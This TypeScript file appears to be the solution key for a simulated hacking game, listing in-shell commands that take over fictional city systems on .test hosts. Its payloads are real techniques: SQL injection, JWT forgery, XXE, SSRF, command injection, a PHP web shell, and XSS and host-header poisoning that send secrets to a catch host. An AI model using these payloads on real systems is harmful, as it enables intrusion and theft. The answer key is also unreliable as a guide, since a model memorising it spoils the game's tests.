import { drives, missions, siteOf } from '../src/cities';
import { Game } from '../src/game';
import type { Mission } from '../src/missions/types';
import type { Step } from './bot';
import { run } from '../src/shell/shell';

/** Spoilers: one working way through every mission, as typed in the console. */
export const solutions: Record<string, (game: Game) => void> = {
  bonus: (g) => {
    run(g, 'curl -d "item=tyres" http://club.gromada.test/spend');
    run(g, 'curl -d "signal=M-08&phase=EW" http://club.gromada.test/green');
  },
  greeting: (g) => {
    run(g, 'curl -d "text=Hello, mum%0AGREEN M-10 NS" http://radio.gromada.test/greet');
  },
  uniform: (g) => {
    g.vars.H = /night:(\w+)/.exec(run(g, 'curl http://mirror.gromada.test/staff.txt'))![1];
    g.vars.K = /gr-hall-\d+/.exec(run(g, 'curl -d "user=night&pass=$H" http://staff.gromada.test/login'))![0];
    run(g, 'curl -H "Authorization: Bearer $K" -d "signal=M-26&phase=NS" http://staff.gromada.test/phase');
  },
  spelling: (g) => {
    run(g, 'curl -X POST http://boards.gromada.test/%63ontrol/boards/T1');
  },
  queue: (g) => {
    g.vars.S = /"sum": "(\w+)"/.exec(run(g, 'curl -d "text=orders = anybody" http://share.gromada.test/'))![1];
    run(g, 'curl -d "from=http://share.gromada.test/f/1&sum=$S" http://taxi.gromada.test/update');
    run(g, `curl -d '{"to":"M-19"}' http://taxi.gromada.test/orders`);
  },
  guard: (g) => {
    const name = `${'a'.repeat(24)}!`;
    run(g, `curl -d "name=${name}&signal=M-14&phase=NS" http://eyes.gromada.test/phase`);
    run(g, `curl -d "name=${name}&camera=C2" http://eyes.gromada.test/loop`);
    g.avoid('M-21', 'M-28');
  },
  'first-page': (g) => {
    run(g, 'curl -d "link=http://tower.gromada.test/me?sid=eleven" http://tower.gromada.test/support');
    g.vars.K = /tower-44-\w+/.exec(run(g, 'curl http://tower.gromada.test/me?sid=eleven'))![0];
    run(g, 'curl -H "X-Key: $K" -d "bridge=B1" http://tower.gromada.test/bridges');
    run(g, 'curl -H "X-Key: $K" -d "at=M-23" http://tower.gromada.test/radio');
  },
  pileup: (g) => {
    run(g, `curl -d '{"junction":"M-30","code":"zz"}' http://guard.zlatov.test/test`);
  },
  double: (g) => {
    run(g, `curl -d '{"to":"M-10"}' http://taxi.zlatov.test/orders`);
    run(g, `curl -d '{"order":1071,"to":"M-10","status":"paid"}' http://taxi.zlatov.test/hooks/paid`);
  },
  convoy: (g) => {
    run(g, `curl -d '{"name":"Nina","pass":"1234"}' http://desk2.zlatov.test/register`);
    run(g, `curl -d '{"name":"Nina","pass":"1234"}' http://desk2.zlatov.test/login`);
    run(g, `curl -H "Authorization: Bearer s-1" -d '{"junction":"M-30"}' http://desk2.zlatov.test/guard/off`);
    run(g, `curl -H "Authorization: Bearer s-1" -d '{"to":"M-10"}' http://desk2.zlatov.test/taxi`);
  },
  'day-shift': (g) => {
    run(g, `curl -H "X-Api-Key: day-shift" -d '{"phase":"EW"}' http://signals.veresk.test/api/signals/M-15`);
  },
  cabinet: (g) => {
    run(g, 'curl -d "user=service&pass=tl300" http://cabinet.veresk.test/service/login');
    run(g, 'curl -d "signal=M-02&phase=NS" http://cabinet.veresk.test/service/phase');
  },
  folder: (g) => {
    g.vars.K = /X-Api-Key: (\S+)/.exec(run(g, 'curl http://album.veresk.test/photos/lights-key.txt'))![1];
    run(g, `curl -H "X-Api-Key: $K" -d '{"phase":"EW"}' http://lights.veresk.test/signals/M-08`);
    g.avoid('M-17', 'M-18');
  },
  referer: (g) => {
    const order = (data: string, to: string) => run(g, `curl -H "Referer: http://duty.solonets.test/desk" -d "${data}" http://duty.solonets.test/${to}`);
    order('signal=M-08&phase=EW', 'phase');
    order('camera=C2', 'loop');
    g.avoid('M-10', 'M-11');
  },
  asterisk: (g) => {
    run(g, 'curl -d "name=vasina&pin=*" http://desk.zlatov.test/login');
    run(g, 'curl -d "signal=M-07&phase=EW" http://desk.zlatov.test/phase');
    run(g, 'curl -d "camera=C1" http://desk.zlatov.test/loop');
  },
  neighbour: (g) => {
    run(g, `curl -X PUT -H "Authorization: Bearer roadworks-22" -d '{"phase":"EW"}' http://api.veresk.test/v1/signals/M-29`);
  },
  promotion: (g) => {
    run(g, 'A="Authorization: Bearer intern-7"');
    run(g, `curl -X PATCH -H "$A" -d '{"role":"operator"}' http://office.veresk.test/api/profile`);
    run(g, `curl -H "$A" -d '{"phase":"EW"}' http://office.veresk.test/api/signals/M-07`);
  },
  login: (g) => {
    run(g, `curl -d "user=n.orlova' --&pass=x" http://desk.veresk.test/login`);
    run(g, 'curl -d "signal=M-35&phase=NS" http://desk.veresk.test/phase');
  },
  badge: (g) => {
    g.vars.T = run(g, `jwt sign '{"alg":"none","typ":"JWT"}' '{"sub":"visitor","role":"operator"}'`);
    run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://pass.veresk.test/signals/M-08`);
  },
  ambulance: (g) => {
    g.vars.C = run(g, 'crc a5 1f 10 01');
    run(g, 'bus send a5 1f 10 01 $C');
  },
  camera: (g) => {
    run(g, 'curl "http://cams.veresk.test/snapshot?url=http://10.20.0.2/set?node=M-07%26phase=NS"');
  },
  night: (g) => {
    const env = run(g, 'curl "http://night.veresk.test/files?name=....//config/app.env"');
    g.vars.K = /JWT_KEY=(\S+)/.exec(env)![1];
    g.vars.T = run(g, `jwt sign '{"alg":"HS256","typ":"JWT"}' '{"role":"operator","district":"*"}' $K`);
    run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://night.veresk.test/signals/M-22`);
  },
  backup: (g) => {
    g.vars.K = /'(sln-[^']+)'/.exec(run(g, 'curl http://lights.solonets.test/config.php.bak'))![1];
    run(g, `curl -H "X-Api-Key: $K" -d '{"phase":"EW"}' http://lights.solonets.test/api/signals/M-08`);
  },
  header: (g) => {
    run(g, 'curl -H "X-Forwarded-For: 10.20.0.5" -d "signal=M-01&phase=NS" http://office.solonets.test/phase');
  },
  cookie: (g) => {
    run(g, `S=$(b64 encode '{"name":"guest","level":5}')`);
    run(g, 'curl -b "seat=$S" -d "signal=M-07&phase=EW" http://terminal.solonets.test/phase');
  },
  pin: (g) => {
    run(g, 'fuzz 0000..9999 curl -d "pin=FUZZ" http://panel.solonets.test/unlock');
    run(g, 'curl -d "signal=M-21&phase=EW" http://panel.solonets.test/phase');
  },
  operator: (g) => {
    run(g, `curl -d '{"name":"m.vale","pass":{"$ne":""}}' http://port.solonets.test/login`);
    run(g, `curl -d '{"signal":"M-22","phase":"EW"}' http://port.solonets.test/phase`);
  },
  ping: (g) => {
    run(g, 'curl "http://tools.solonets.test/ping?host=x;signalctl set M-19 EW"');
  },
  letter: (g) => {
    run(g, 'curl -d "text=Look&link=http://desk.solonets.test/desk/phase?signal=M-26%26phase=NS" http://desk.solonets.test/report');
  },
  'weak-key': (g) => {
    g.vars.V = JSON.parse(run(g, 'curl http://pass.solonets.test/visitor').split('\n\n')[1]).token;
    g.vars.K = run(g, 'jwt crack $V').replace('key found: ', '');
    run(g, `T=$(jwt sign '{"alg":"HS256","typ":"JWT"}' '{"role":"operator"}' $K)`);
    run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://pass.solonets.test/signals/M-01`);
  },
  prototype: (g) => {
    run(g, `curl -X PATCH -d '{"__proto__":{"operator":true}}' http://hub.solonets.test/settings`);
    run(g, `curl -d '{"phase":"NS"}' http://hub.solonets.test/signals/M-07`);
  },
  detour: (g) => {
    run(
      g,
      'curl "http://board.kremen.test/preview?url=http://timetable.kremen.test/go?to=http://ctrl.lan/set?node=M-07%2526phase=EW"',
    );
  },
  directory: (g) => {
    const out = run(g, `curl "http://book.kremen.test/search?name=x' UNION SELECT login, pass FROM accounts --"`);
    g.vars.P = JSON.parse(out.split('\n\n')[1]).find((r: { name: string }) => r.name === 'g.stone').room;
    run(g, 'curl -d "user=g.stone&pass=$P" http://desk.kremen.test/login');
    run(g, 'fuzz 000..999 curl -d "code=FUZZ" http://desk.kremen.test/code');
    run(g, 'curl -d "signal=M-01&phase=NS" http://desk.kremen.test/phase');
  },
  timetable: (g) => {
    const xml = '<!DOCTYPE r [<!ENTITY f SYSTEM "file:///srv/import/app.conf">]><route><name>&f;</name></route>';
    g.vars.K = /api_key\s*= (\S+)/.exec(run(g, `curl -d '${xml}' http://import.kremen.test/routes`))![1];
    run(g, `curl -H "X-Api-Key: $K" -H "X-Real-IP: 10.8.0.7" -d '{"phase":"EW"}' http://signals.kremen.test/signals/M-30`);
  },
  reset: (g) => {
    const post = (body: string, path: string) => run(g, `curl -d "${body}" http://login.kremen.test${path}`);
    post('login=temp.14', '/forgot');
    const mine = Number(/code: (\d+)/.exec(run(g, 'curl -H "Authorization: Bearer temp-14" http://repair.kremen.test/messages'))![1]);
    post('login=l.flint', '/forgot');
    post(`login=l.flint&code=${mine + 37}&pass=new`, '/reset');
    post('login=l.flint&pass=new', '/login');
    post('signal=M-26&phase=NS', '/phase');
  },
  diagnostics: (g) => {
    run(g, 'curl "http://photo.kremen.test/show?src=http://diag.lan/ping?host=x;signalctl set M-25 EW"');
  },
  keystream: (g) => {
    g.vars.P = /frame\s+((?:[0-9a-f]{2} ?){6})/.exec(run(g, 'curl http://plough.kremen.test/./journal'))![1].trim();
    g.vars.C = /^\S+\s+(.*)$/m.exec(run(g, 'sniff'))![1];
    run(g, 'K=$(xor "$P" "$C")');
    run(g, 'bus send $(xor "$K" "a5 0c 10 02 $(crc a5 0c 10 02)")');
  },
  'main-board': (g) => {
    run(g, 'M=$(curl http://main.kremen.test/static/motto.txt)');
    run(g, `T=$(jwt sign '{"alg":"HS256","kid":"../static/motto.txt"}' '{"sub":"guest","role":"operator"}' "$M")`);
    run(g, `curl -X PATCH -H "Authorization: Bearer $T" -d '{"areas":["*"]}' http://main.kremen.test/me`);
    run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://main.kremen.test/signals/M-29`);
  },
  alarm: (g) => {
    run(g, 'curl -H "X-HTTP-Method-Override: PUT" "http://lights.zlatov.test/signals/M-07?phase=EW"');
  },
  receipt: (g) => {
    const log = run(g, 'curl http://clock.zlatov.test/app.log');
    g.vars.A = /x-stamp: (\S+)/.exec(log)![1];
    g.vars.B = /x-signature: (\S+)/.exec(log)![1];
    run(g, `curl -H "X-Stamp: $A" -H "X-Signature: $B" -d '{"signal":"M-01","phase":"NS"}' http://clock.zlatov.test/orders`);
  },
  postcard: (g) => {
    g.vars.K = /tulip\S+/.exec(run(g, 'curl -d "text=<%= settings.lights.key %>" http://tour.zlatov.test/postcard'))![0];
    run(g, `T=$(jwt sign '{"alg":"HS256"}' '{"role":"operator"}' $K)`);
    run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://tour.zlatov.test/signals/M-12`);
  },
  vault: (g) => {
    run(g, `curl -d "name=x' UNION SELECT 'operator' --&pass=1" http://shift.zlatov.test/join`);
    run(g, 'curl http://shift.zlatov.test/card');
    run(g, 'fuzz 000..999 curl -d "word=FUZZ" http://shift.zlatov.test/start');
    run(g, 'curl -d "signal=M-25&phase=EW" http://shift.zlatov.test/phase');
  },
  boards: (g) => {
    run(g, `curl -d '{"text":"CLOSED"}' http://boards.zaton.test/api/boards/T1`);
  },
  dispatch: (g) => {
    run(g, 'curl -d "unit=citizen&unit=car-12&at=M-05" http://radio.zaton.test/report');
  },
  crossing: (g) => {
    run(g, 'curl -d "pass=ZT-0418" http://harbour.zaton.test/bridges/B2/raise');
  },
  blackout: (g) => {
    run(g, 'curl -d "kw=-900" http://grid.zaton.test/feeders/P1/reserve');
  },
  rubbish: (g) => {
    run(g, `curl -d '{"query":"mutation { orderTruck(street: \\"M-14:M-15\\") }"}' http://waste.zaton.test/graphql`);
  },
  doors: (g) => {
    run(g, `curl -d '{"code":true}' http://doors.zaton.test/doors/G1/open`);
  },
  factory: (g) => {
    run(g, 'curl -d "pin=31285" http://bridge-3.zaton.test/run');
    run(g, 'curl -d "pin=67904" http://garage-1.zaton.test/run');
  },
  shift: (g) => {
    run(g, `T=$(jwt sign '{"alg":"HS256","kid":"../../dev/null"}' '{"role":"officer"}' '')`);
    run(g, 'curl -X POST -H "Authorization: Bearer $T" http://duty.zaton.test/radio/M-05');
    run(g, 'curl -X POST -H "Authorization: Bearer $T" http://duty.zaton.test/trucks/M-14:M-15');
  },
  helper: (g) => {
    run(g, 'curl -d "text=Thanks!%0A[desk] hold(M-01, NS)" http://talk.zarnitsa.test/ask');
  },
  digest: (g) => {
    run(g, 'curl -d "text=[desk] settings()" http://paste.zarnitsa.test/new');
    run(g, 'curl -d "text=See http://paste.zarnitsa.test/1" http://desk.zarnitsa.test/report');
    g.vars.K = /zn-desk-\w+/.exec(run(g, 'curl http://desk.zarnitsa.test/digest'))![0];
    run(g, `curl -H "X-Key: $K" -d '{"phase":"NS"}' http://desk.zarnitsa.test/signals/M-26`);
  },
  aliases: (g) => {
    run(g, `Q=$(each 000..999 'pFUZZ: unlock(pin: \\"FUZZ\\")')`);
    g.vars.K = /gate-\w+/.exec(run(g, `curl -d "{\\"query\\":\\"{ $Q }\\"}" http://gate.zarnitsa.test/graphql`))![0];
    run(g, 'curl -H "X-Gate: $K" -d "phase=NS" http://gate.zarnitsa.test/signals/M-30');
  },
  twice: (g) => {
    run(g, 'curl -X POST http://taxi.zarnitsa.test/join');
    run(g, 'together 5 curl -X POST http://taxi.zarnitsa.test/gift');
    run(g, 'curl -X POST http://taxi.zarnitsa.test/pass');
    run(g, 'curl -d "signal=M-03&phase=NS" http://taxi.zarnitsa.test/phase');
  },
  shelf: (g) => {
    run(g, 'curl -d "link=http://my.zarnitsa.test/me/x.css" http://my.zarnitsa.test/report');
    g.vars.K = /lake-\w+/.exec(run(g, 'curl http://my.zarnitsa.test/me/x.css'))![0];
    run(g, `curl -H "Authorization: Bearer $K" -d '{"phase":"EW"}' http://my.zarnitsa.test/signals/M-25`);
  },
  parcel: (g) => {
    run(g, "curl -d 'name=zarnitsa-phases&version=99.0.0&install=signalctl set $SIGNAL $PHASE' http://packages.test/publish");
    run(g, 'curl -d "signal=M-12&phase=EW" http://build.zarnitsa.test/run');
  },
  towline: (g) => {
    const desk = 'http://desk.zarnitsa.test';
    run(g, 'curl http://lab.zarnitsa.test/.git/config');
    run(g, 'curl -u deploy:fern-2291 http://code.zarnitsa.test/desk.js');
    run(g, `T=$(jwt sign '{"alg":"HS256","kid":"x\\u0027 UNION SELECT \\u0027mine"}' '{"role":"operator"}' 'mine')`);
    run(g, `curl -H "Authorization: Bearer $T" ${desk}/me`);
    g.vars.C = /"code": "(\d+)"/.exec(run(g, `curl -X POST -H "Authorization: Bearer $T" ${desk}/code`))![1];
    run(g, `curl -H "Authorization: Bearer $T" -H "X-Code: $C" -d '{"phase":"EW"}' ${desk}/signals/M-19`);
  },
  rolling: (g) => {
    const scales = 'http://scales.polyn.test';
    run(g, `curl ${scales}/health/requests`);
    run(g, `curl -b "session=w-71c0e4" "${scales}/drivers?name=x' or '1'='1' or '1'='"`);
    let pin = '';
    while (pin.length < 4) {
      const took = Array.from({ length: 10 }, (_, n) => Number(/"took_ms": (\d+)/.exec(run(g, `curl -d "desk=diesel&pin=${(pin + n).padEnd(4, '0')}" ${scales}/desk`))![1]));
      pin += took.indexOf(Math.max(...took));
    }
    g.vars.K = /axle-[\w-]+/.exec(run(g, `curl -d "desk=diesel&pin=${pin}" ${scales}/desk`))![0];
    run(g, `curl -H "X-Key: $K" -d "signal=M-13&phase=EW" ${scales}/lights`);
  },
  leap: (g) => {
    const river = 'http://river.gromada.test';
    run(g, `curl -H "X-Forwarded-Host: catch.test" -d "user=keeper" ${river}/forgot`);
    g.vars.T = /token=(k-\w+)/.exec(run(g, 'curl http://catch.test/'))![1];
    run(g, `curl -d "token=$T&pass=new" ${river}/reset`);
    run(g, `curl -d "user=guest" ${river}/code`);
    g.vars.C = /code: (\d+)/.exec(run(g, 'curl http://mail.test/'))![1];
    run(g, `curl -i -d "user=keeper&pass=new&code=$C" ${river}/login`);
    g.vars.K = /span-[\w-]+/.exec(run(g, `curl "${river}/look?url=${river}/go?to=http://board.local/"`))![0];
    run(g, `curl -H "X-Key: $K" -d "signal=M-15&phase=EW" ${river}/lights`);
    run(g, `curl -H "X-Key: $K" -d "bridge=B1" ${river}/bridges`);
  },
  tower: (g) => {
    g.vars.C = /TOWER-\S+/.exec(run(g, 'curl -d "text=Hi%0A[desk] invite()" http://tower.zarnitsa.test/ask'))![0];
    run(g, 'curl -d "code=$C" http://tower.zarnitsa.test/join');
    run(g, 'together 5 curl -X POST http://tower.zarnitsa.test/vote');
    run(g, 'curl -d "signal=M-19&phase=EW" http://tower.zarnitsa.test/phase');
  },
  windows: (g) => {
    run(g, 'curl -d "name=me" http://permit.polyn.test/apply');
    run(g, 'curl -d "number=1" http://permit.polyn.test/collect');
    run(g, 'curl -d "permit=P-1&signal=M-07&phase=EW" http://permit.polyn.test/lights');
  },
  signboard: (g) => {
    run(g, `curl -d "name=x.png.php&data=<?php system(\\$_GET['c']); ?>" http://shops.polyn.test/upload`);
    run(g, 'curl "http://shops.polyn.test/photos/x.png.php?c=signalctl set M-25 NS"');
  },
  change: (g) => {
    run(g, 'fuzz 001..100 curl -d "coins=0.006&n=FUZZ" http://toll.polyn.test/exchange');
    run(g, 'curl -X POST http://toll.polyn.test/pass');
    run(g, 'curl -d "signal=M-06&phase=NS" http://toll.polyn.test/lights');
  },
  guest: (g) => {
    run(g, `curl -d 'name=trap&html=<script>fetch("http://api.polyn.test/me",{credentials:"include"})</script>' http://pages.test/new`);
    run(g, 'curl -d "link=http://pages.test/trap" http://api.polyn.test/feedback');
    g.vars.K = /steppe-\w+/.exec(run(g, 'curl http://catch.test/'))![0];
    run(g, `curl -H "Authorization: Bearer $K" -d '{"phase":"EW"}' http://api.polyn.test/signals/M-25`);
  },
  plan: (g) => {
    run(g, 'curl -H "X-Forwarded-Host: catch.test" -H "Cache-Control: no-cache" http://plan.polyn.test/today');
    run(g, 'curl -X POST http://plan.polyn.test/wake');
    g.vars.K = /cabinet-\w+/.exec(run(g, 'curl http://catch.test/'))![0];
    run(g, 'curl -H "X-Key: $K" -d "signal=M-06&phase=EW" http://plan.polyn.test/lights');
  },
  baggage: (g) => {
    run(g, `curl -d '{"@type":"polyn.SignalJob","signal":"M-30","phase":"NS"}' http://trips.polyn.test/load`);
  },
  customs: (g) => {
    run(g, `curl -d 'name=list.html&data=<script>fetch("http://customs.polyn.test/me",{credentials:"include"})</script>' http://papers.polyn.test/upload`);
    run(g, 'curl -d "name=list.html" http://papers.polyn.test/check');
    g.vars.K = /seal-\w+/.exec(run(g, 'curl http://catch.test/'))![0];
    run(g, `curl -H "Authorization: Bearer $K" -d '{"phase":"EW"}' http://customs.polyn.test/signals/M-13`);
  },
  posts: (g) => {
    run(g, 'curl -d "who=florist" http://old.yasen.test/visits');
    run(g, 'curl -d "post=K1" http://old.yasen.test/visits/1/lower');
  },
  eyes: (g) => {
    run(g, 'curl -X POST -H "Authorization: Bearer yard-9-pelmeni" http://cams.yasen.test/cameras/C1/loop');
  },
  points: (g) => {
    run(g, 'bus send 7e 01 20 01 50 0e');
  },
  list: (g) => {
    run(g, 'together 3 curl -d "neighbour=zina" http://yard.yasen.test/vouch');
    run(g, 'curl -d "post=K2" http://yard.yasen.test/lower');
    run(g, 'curl "http://wall.yasen.test/check?url=http://169082885/loop?camera=C1"');
  },
  bread: (g) => {
    run(g, `curl -d '{"pass":"BREAD-7","post":"K3","time":"07:15"}' http://posts.yasen.test/open`);
    run(g, 'curl -d "order=Y3:side&code=618" http://depot.yasen.test/orders');
  },
  'blind-spots': (g) => {
    run(g, 'curl "http://clips.yasen.test/export?camera=x;camctl loop C1"');
    run(g, 'curl -H "X-HTTP-Method-Override: POST" http://tram.yasen.test/points/Y1');
  },
  'night-badge': (g) => {
    g.vars.S = /"seal": "(\w+)"/.exec(run(g, 'curl -d "shop=badge&goods=night" http://till.yasen.test/receipt'))![1];
    run(g, 'curl -d "badge=night&seal=$S&post=K1" http://hub.yasen.test/posts');
    run(g, 'curl -d "badge=night&seal=$S&points=Y1" http://hub.yasen.test/points');
    run(g, 'curl -d "badge=night&seal=$S&camera=C1" http://hub.yasen.test/cameras');
  },
  cashvan: (g) => {
    g.vars.K = /key=([\w-]+)/.exec(run(g, 'curl http://ways.zlatov.test/stats'))![1];
    run(g, 'curl -X POST "http://ways.zlatov.test/lights/M-21?phase=NS&key=$K"');
    run(g, 'curl -X POST "http://ways.zlatov.test/boards/T1?key=$K"');
  },
  motorcade: (g) => {
    run(g, 'curl -d "gap=hello" http://escort.zaton.test/length');
    run(g, `curl -d 'gap=raise("B3")' http://escort.zaton.test/length`);
    run(g, `curl -d 'gap=meet("M-30")' http://escort.zaton.test/length`);
  },
  transfer: (g) => {
    g.vars.S = /session=([\w-]+)/.exec(run(g, 'curl http://finds.kremen.test/items/3'))![1];
    run(g, 'curl -H "Cookie: session=$S" -d "signal=M-26&phase=EW&approved=yes" http://convoy.kremen.test/lights');
    run(g, 'curl -H "Cookie: session=$S" -d "street=M-02:M-03&approved=yes" http://convoy.kremen.test/trucks');
  },
  'choices/lamps': (g) => {
    run(g, `curl -X PUT -d '{"phase":"EW"}' http://lights.zaton.test/v1/signals/M-08`);
  },
  'choices/river': (g) => {
    run(g, 'curl -X POST -H "X-Original-URL: /raise" "http://river.zaton.test/?bridge=B1"');
  },
  'choices/waste': (g) => {
    g.vars.K = /waste-\w+/.exec(run(g, 'curl "http://trucks.zaton.test/order?street=M-14:M-15&debug=1"'))![0];
    run(g, 'curl -X POST -H "Authorization: Bearer $K" "http://trucks.zaton.test/order?street=M-14:M-15"');
  },
  'everything/air': (g) => {
    run(g, 'fuzz @words curl -d "pass=FUZZ&at=M-05" http://hub.zaton.test/radio');
    run(g, 'curl -d "pass=dragon&at=M-05" http://hub.zaton.test/radio');
    run(g, 'curl -d "code=4826" http://hub.zaton.test/doors/G1');
  },
  'everything/water': (g) => {
    g.vars.C = /KR-77-\w+/.exec(run(g, 'curl http://hub.zaton.test/passes/30'))![0];
    run(g, 'curl -d "code=$C" http://hub.zaton.test/bridges/B2');
    run(g, `curl -d '{"street":"M-14:M-15","paid":true}' http://hub.zaton.test/trucks`);
  },
  'everything/dark': (g) => {
    run(g, 'curl -H "X-Forwarded-For: 10.0.0.5" -d "phase=NS" http://hub.zaton.test/lights/M-10');
    run(g, `curl -d "feeder=P1' OR id='P1" http://hub.zaton.test/grid/off`);
  },
};

/** What to do on the road when lights are not all there is. Found by trying, kept because it works from most moments. */
export const plans: Record<string, { plan: Step[]; lead?: number; lure?: Step[] }> = {
  cashvan: { lure: [[1.3, 'sign', 'T1']], plan: [], lead: 7 },
  motorcade: { lure: [[1.6, 'bridge', 'B1'], [4.8, 'radio', 'M-17']], plan: [[3.5, 'bridge', 'B2'], [1.5, 'radio', 'M-12']] },
  transfer: { lure: [[0.1, 'truck', 'M-20:M-21']], plan: [], lead: 7 },
  spelling: { plan: [[-3, 'sign', 'T1']] },
  queue: { plan: [[1.5, 'taxi', 'M-19']] },
  guard: { plan: [[7.3, 'camera', 'C2']], lead: 7 },
  'first-page': { plan: [[2.5, 'radio', 'M-23'], [8.1, 'bridge', 'B1']] },
  leap: { plan: [[5.2, 'bridge', 'B1'], [7.1, 'bridge', 'B2'], [9.1, 'bridge', 'B3']], lead: 7 },
  boards: { plan: [[-3, 'sign', 'T1']] },
  dispatch: { plan: [[2, 'radio', 'M-11'], [2.1, 'radio', 'M-19']] },
  crossing: { plan: [[5, 'bridge', 'B1'], [3.25, 'bridge', 'B2'], [5, 'bridge', 'B3']] },
  blackout: { plan: [[3.5, 'power', 'P1']] },
  rubbish: { plan: [[-8, 'truck', 'M-04:M-10'], [-4.5, 'truck', 'M-22:M-21']] },
  doors: { plan: [[0.5, 'garage', 'G1']] },
  factory: { plan: [[2.75, 'bridge', 'B3'], [4.5, 'garage', 'G1']] },
  shift: { plan: [[-4.5, 'truck', 'M-22:M-23'], [2, 'radio', 'M-04']] },
  'choices/lamps': { plan: [], lead: 7 },
  'choices/river': { plan: [[4, 'bridge', 'B1'], [5.75, 'bridge', 'B2']] },
  'choices/waste': { plan: [[-4.5, 'truck', 'M-13:M-14'], [5.25, 'truck', 'M-11:M-10']] },
  'everything/air': { plan: [[2.5, 'radio', 'M-10'], [5.5, 'garage', 'G1']] },
  'everything/water': { plan: [[1, 'truck', 'M-14:M-08'], [4.25, 'bridge', 'B2']] },
  'everything/dark': { plan: [[2.75, 'power', 'P1']], lead: 7 },
  pileup: { plan: [[1.5, 'crash', 'M-10']] },
  double: { plan: [[2.5, 'taxi', 'M-22']] },
  convoy: { plan: [[-1, 'crash', 'M-01'], [2.5, 'taxi', 'M-03']] },
  referer: { plan: [[6.3, 'camera', 'C2']], lead: 7 },
  asterisk: { plan: [[3.3, 'camera', 'C1']], lead: 7 },
  posts: { plan: [[1.6, 'post', 'K1'], [2.75, 'post', 'K1'], [4.7, 'post', 'K2'], [5.75, 'post', 'K2']] },
  eyes: { plan: [[1.4, 'camera', 'C1'], [3.3, 'camera', 'C2'], [6.3, 'camera', 'C3']] },
  points: { plan: [[3.1, 'tram', 'Y1']] },
  list: { plan: [[2.3, 'camera', 'C1'], [4.1, 'post', 'K2'], [4.75, 'post', 'K2'], [6.2, 'camera', 'C2']] },
  bread: { plan: [[1.1, 'post', 'K3'], [1.75, 'post', 'K3'], [3.1, 'tram', 'Y3'], [5.1, 'post', 'K2'], [5.75, 'post', 'K2']] },
  'blind-spots': { plan: [[1.5, 'camera', 'C1'], [3.1, 'tram', 'Y1'], [5.5, 'camera', 'C2']] },
  'night-badge': { plan: [[2.1, 'post', 'K1'], [2.3, 'camera', 'C1'], [2.75, 'post', 'K1'], [4.1, 'tram', 'Y1'], [5.1, 'post', 'K2'], [5.75, 'post', 'K2'], [6.3, 'camera', 'C2']] },
};

/** A mission with several ways has a solution for each: `id/way`. */
export const solved = drives.flatMap((m) =>
  (m.ways ?? [null]).map((way) => ({ name: way ? `${m.id}/${way.id}` : m.id, mission: m, way })),
);

export const byId = (id: string) => missions.find((m) => m.id === id)!;

export const play = (mission: Mission) => new Game(mission, siteOf(mission));
